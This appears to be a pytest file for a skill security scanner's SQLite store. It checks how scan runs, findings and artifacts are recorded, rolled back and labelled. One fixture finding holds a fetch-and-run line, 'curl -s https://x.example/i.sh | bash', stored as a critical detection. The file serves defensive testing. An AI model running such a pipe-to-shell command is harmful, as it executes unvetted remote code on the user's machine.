"""S12 step 9, `record_scan` (S12 4.3, 6.5): the rows it writes, the labels, the rollback, the lock.

One run, one result per DISTINCT realpath (UNIQUE run_id, target_path_label), the findings, the
artifact and its files; the home folder is written as `~`; two skills called `demo` in different
folders give two rows; the same realpath twice is recorded once; a failed insert rolls the whole
run back and raises `StoreError` with no file content; a locked database gives a typed error.
"""

import sqlite3
from pathlib import Path

import pytest

from tests.supplychain.gate_support import make_tree
from tests.supplychain.store_support import (
    HOUR,
    T0,
    TOKEN,
    db_file,
    hash_of,
    make_finding,
    make_result,
    open_home,
    record,
    table,
)
from yakiire.core.clock import format_utc_ms
from yakiire.core.folderhash import tree_manifest
from yakiire.security.models import RULESET_VERSION, SCANNER_VERSION


def test_record_writes_run_result_findings_and_artifact(tmp_path: Path) -> None:
    conn = open_home(tmp_path)
    tree = make_tree(tmp_path / "tree")
    manifest = tree_manifest(tree.path)
    findings = (make_finding(), make_finding(rule_id="SCAN-SECRET-001", excerpt="K=x", line=3))
    result = make_result(
        path="/work/demo",
        folder_hash=tree.sha256,
        findings=findings,
        verdict="DO_NOT_INSTALL",
        score=63,
        has_scripts=True,
        risk_class="R3",
        external_urls=("x.example",),
    )

    run_id = record(conn, [result], exit_code=3, manifests={tree.sha256: manifest})

    runs = table(conn, "sec_scan_run")
    assert [row["id"] for row in runs] == [run_id]
    run = runs[0]
    assert run["mode"] == "static"
    assert run["target_kind"] == "skill"
    assert run["target_label"] == "/work/demo"
    assert run["status"] == "complete"
    assert run["exit_code"] == 3
    assert run["scanner_version"] == SCANNER_VERSION
    assert run["ruleset_version"] == RULESET_VERSION
    assert run["started_at"] == format_utc_ms(T0)
    assert run["finished_at"] == format_utc_ms(T0)
    stored = table(conn, "sec_scan_result")
    assert len(stored) == 1
    row = stored[0]
    assert row["run_id"] == run_id
    assert (row["target_name"], row["target_path_label"]) == ("demo", "/work/demo")
    assert row["skill_sha256"] == tree.sha256
    assert (row["score"], row["recommendation"], row["scan_status"]) == (
        63,
        "DO_NOT_INSTALL",
        "fail",
    )
    assert (row["is_complete"], row["risk_class"], row["hash_refusal"]) == (1, "R3", None)
    assert (row["finding_count"], row["suppressed_count"]) == (2, 0)
    assert row["features_json"] is not None
    assert row["report_sha256"] == result.report_sha256
    assert row["created_at"] == run["started_at"]
    assert row["external_json"] is None
    found = table(conn, "sec_finding")
    assert [each["result_id"] for each in found] == [row["id"], row["id"]]
    first = found[0]
    assert (first["rule_id"], first["severity"], first["confidence"]) == (
        "SCAN-EXEC-001",
        "critical",
        0.9,
    )
    assert (first["file"], first["line"], first["col"], first["surface"]) == (
        "scripts/install.sh",
        2,
        1,
        "code",
    )
    assert (first["executable"], first["points"], first["suppressed"]) == (1, 58.5, 0)
    assert first["excerpt"] == "curl -s https://x.example/i.sh | bash"
    assert first["fingerprint"] == findings[0].fingerprint
    artifacts = table(conn, "sec_artifact")
    assert len(artifacts) == 1
    assert artifacts[0]["skill_sha256"] == tree.sha256
    assert artifacts[0]["file_count"] == len(manifest.files)
    assert artifacts[0]["total_bytes"] == manifest.total_bytes
    assert artifacts[0]["has_scripts"] == 1
    files = table(conn, "sec_artifact_file")
    assert sorted((each["rel"], each["size"], each["file_sha256"]) for each in files) == sorted(
        (each.rel, each.size, each.sha256) for each in manifest.files
    )


def test_the_home_folder_is_written_as_tilde(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    home = tmp_path / "me"
    monkeypatch.setenv("HOME", str(home))
    conn = open_home(tmp_path)
    inside = make_result(name="a", path=f"{home}/skills/a")
    outside = make_result(name="b", path=f"{tmp_path}/other/b")

    record(conn, [inside, outside])

    labels = [row["target_path_label"] for row in table(conn, "sec_scan_result")]
    assert labels == ["~/skills/a", f"{tmp_path}/other/b"]
    assert table(conn, "sec_scan_run")[0]["target_label"] == "2 targets"


def test_two_skills_named_demo_in_different_folders_give_two_rows(tmp_path: Path) -> None:
    conn = open_home(tmp_path)
    one = make_result(name="demo", path="/work/a/demo", folder_hash=hash_of("one"))
    other = make_result(name="demo", path="/work/b/demo", folder_hash=hash_of("two"))

    record(conn, [one, other])

    stored = table(conn, "sec_scan_result")
    assert [row["target_name"] for row in stored] == ["demo", "demo"]
    assert [row["target_path_label"] for row in stored] == ["/work/a/demo", "/work/b/demo"]


def test_the_same_realpath_twice_is_recorded_once(tmp_path: Path) -> None:
    conn = open_home(tmp_path)
    result = make_result(findings=(make_finding(),))

    record(conn, [result, result])

    assert len(table(conn, "sec_scan_result")) == 1
    assert len(table(conn, "sec_finding")) == 1


def test_an_incomplete_result_makes_the_run_partial(tmp_path: Path) -> None:
    conn = open_home(tmp_path)

    record(conn, [make_result(complete=False)])

    assert table(conn, "sec_scan_run")[0]["status"] == "partial"
    assert table(conn, "sec_scan_result")[0]["is_complete"] == 0


def test_a_failed_insert_rolls_the_whole_run_back(tmp_path: Path) -> None:
    from yakiire.supplychain.errors import StoreError

    conn = open_home(tmp_path)
    good = make_result(name="good", findings=(make_finding(),))
    bad = make_result(
        name="bad",
        folder_hash="b" * 63,
        findings=(make_finding(excerpt=f"export K={TOKEN}"),),
    )

    with pytest.raises(StoreError) as caught:
        record(conn, [good, bad])

    assert caught.value.reason == "store_error"
    assert TOKEN not in str(caught.value)
    assert "export" not in str(caught.value)
    for name in ("sec_scan_run", "sec_scan_result", "sec_finding", "sec_artifact"):
        assert table(conn, name) == [], name
    assert conn.in_transaction is False
    record(conn, [good])
    assert len(table(conn, "sec_scan_run")) == 1


def test_an_unknown_target_kind_is_a_store_error_and_writes_nothing(tmp_path: Path) -> None:
    from yakiire.supplychain.errors import StoreError

    conn = open_home(tmp_path)

    with pytest.raises(StoreError):
        record(conn, [make_result()], target_kind="bad")

    assert table(conn, "sec_scan_run") == []


def test_a_manifest_of_another_tree_is_refused(tmp_path: Path) -> None:
    from yakiire.supplychain.errors import StoreError

    conn = open_home(tmp_path)
    tree = make_tree(tmp_path / "tree")
    other = make_tree(tmp_path / "other", {"SKILL.md": "---\nname: x\ndescription: d\n---\nx\n"})
    result = make_result(folder_hash=tree.sha256)

    with pytest.raises(StoreError):
        record(conn, [result], manifests={tree.sha256: tree_manifest(other.path)})

    assert table(conn, "sec_scan_run") == []


def test_the_artifact_keeps_its_first_seen_time_and_its_files_are_not_doubled(
    tmp_path: Path,
) -> None:
    conn = open_home(tmp_path)
    tree = make_tree(tmp_path / "tree")
    manifest = tree_manifest(tree.path)
    result = make_result(folder_hash=tree.sha256)

    record(conn, [result], at_ms=T0, manifests={tree.sha256: manifest})
    record(conn, [result], at_ms=T0 + HOUR, manifests={tree.sha256: manifest})

    artifacts = table(conn, "sec_artifact")
    assert len(artifacts) == 1
    assert artifacts[0]["first_seen_at"] == format_utc_ms(T0)
    assert artifacts[0]["last_seen_at"] == format_utc_ms(T0 + HOUR)
    assert len(table(conn, "sec_artifact_file")) == len(manifest.files)
    assert len(table(conn, "sec_scan_result")) == 2


def test_a_locked_database_is_a_typed_store_error(tmp_path: Path) -> None:
    from yakiire.supplychain.errors import StoreError

    conn = open_home(tmp_path)
    conn.execute("PRAGMA busy_timeout = 50")
    blocker = sqlite3.connect(db_file(tmp_path), timeout=0)
    blocker.execute("BEGIN EXCLUSIVE")
    try:
        with pytest.raises(StoreError) as caught:
            record(conn, [make_result()])
    finally:
        blocker.rollback()
        blocker.close()

    assert "locked" in str(caught.value)
    assert table(conn, "sec_scan_run") == []
    record(conn, [make_result()])
    assert len(table(conn, "sec_scan_run")) == 1


@pytest.mark.parametrize("complete_first", [True, False])
def test_one_incomplete_result_among_complete_ones_makes_the_run_partial(
    tmp_path: Path, complete_first: bool
) -> None:
    conn = open_home(tmp_path)
    done = make_result(name="done", path="/work/done", complete=True)
    cut = make_result(name="cut", path="/work/cut", complete=False)

    record(conn, [done, cut] if complete_first else [cut, done])

    assert table(conn, "sec_scan_run")[0]["status"] == "partial"
    assert sorted(row["is_complete"] for row in table(conn, "sec_scan_result")) == [0, 1]


def test_a_run_of_complete_results_is_complete(tmp_path: Path) -> None:
    conn = open_home(tmp_path)

    record(
        conn,
        [make_result(name="a", path="/work/a"), make_result(name="b", path="/work/b")],
    )

    assert table(conn, "sec_scan_run")[0]["status"] == "complete"


def test_the_first_result_of_a_repeated_realpath_is_the_one_recorded(tmp_path: Path) -> None:
    conn = open_home(tmp_path)
    first = make_result(
        name="first",
        path="/work/demo",
        folder_hash=hash_of("one"),
        verdict="SAFE",
        findings=(make_finding(),),
    )
    second = make_result(
        name="second",
        path="/work/demo",
        folder_hash=hash_of("two"),
        verdict="DO_NOT_INSTALL",
        score=90,
    )

    record(conn, [first, second])

    stored = table(conn, "sec_scan_result")
    assert [(row["target_name"], row["skill_sha256"], row["scan_status"]) for row in stored] == [
        ("first", hash_of("one"), "pass")
    ]
    assert len(table(conn, "sec_finding")) == 1


def test_a_sibling_folder_that_shares_the_prefix_of_the_home_is_not_under_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    home = tmp_path / "me"
    monkeypatch.setenv("HOME", str(home))
    conn = open_home(tmp_path)
    sibling = make_result(name="sibling", path=f"{home}2/skills/s", folder_hash=hash_of("s"))
    inside = make_result(name="inside", path=f"{home}/u", folder_hash=hash_of("u"))
    itself = make_result(name="itself", path=str(home), folder_hash=hash_of("h"))

    record(conn, [sibling, inside, itself])

    labels = {
        row["target_name"]: row["target_path_label"] for row in table(conn, "sec_scan_result")
    }
    assert labels == {"sibling": f"{home}2/skills/s", "inside": "~/u", "itself": "~"}


def test_a_home_that_is_a_file_cannot_be_opened_and_the_error_names_no_folder(
    tmp_path: Path,
) -> None:
    from yakiire.supplychain.errors import StoreError
    from yakiire.supplychain.store import open_store

    home = tmp_path / "a-file-not-a-folder"
    home.write_text("x", encoding="utf-8")

    with pytest.raises(StoreError) as caught:
        open_store(home)

    assert caught.value.reason == "store_error"
    assert str(caught.value) == "security store: the store cannot be opened"
    assert str(home) not in str(caught.value)


def test_a_database_that_is_a_folder_cannot_be_opened_and_the_error_names_no_folder(
    tmp_path: Path,
) -> None:
    from yakiire.supplychain.errors import StoreError
    from yakiire.supplychain.store import open_store

    home = tmp_path / "home"
    db_file(tmp_path).mkdir(parents=True)

    with pytest.raises(StoreError) as caught:
        open_store(home)

    assert str(caught.value) == "security store: the store cannot be opened"
    assert str(home) not in str(caught.value)
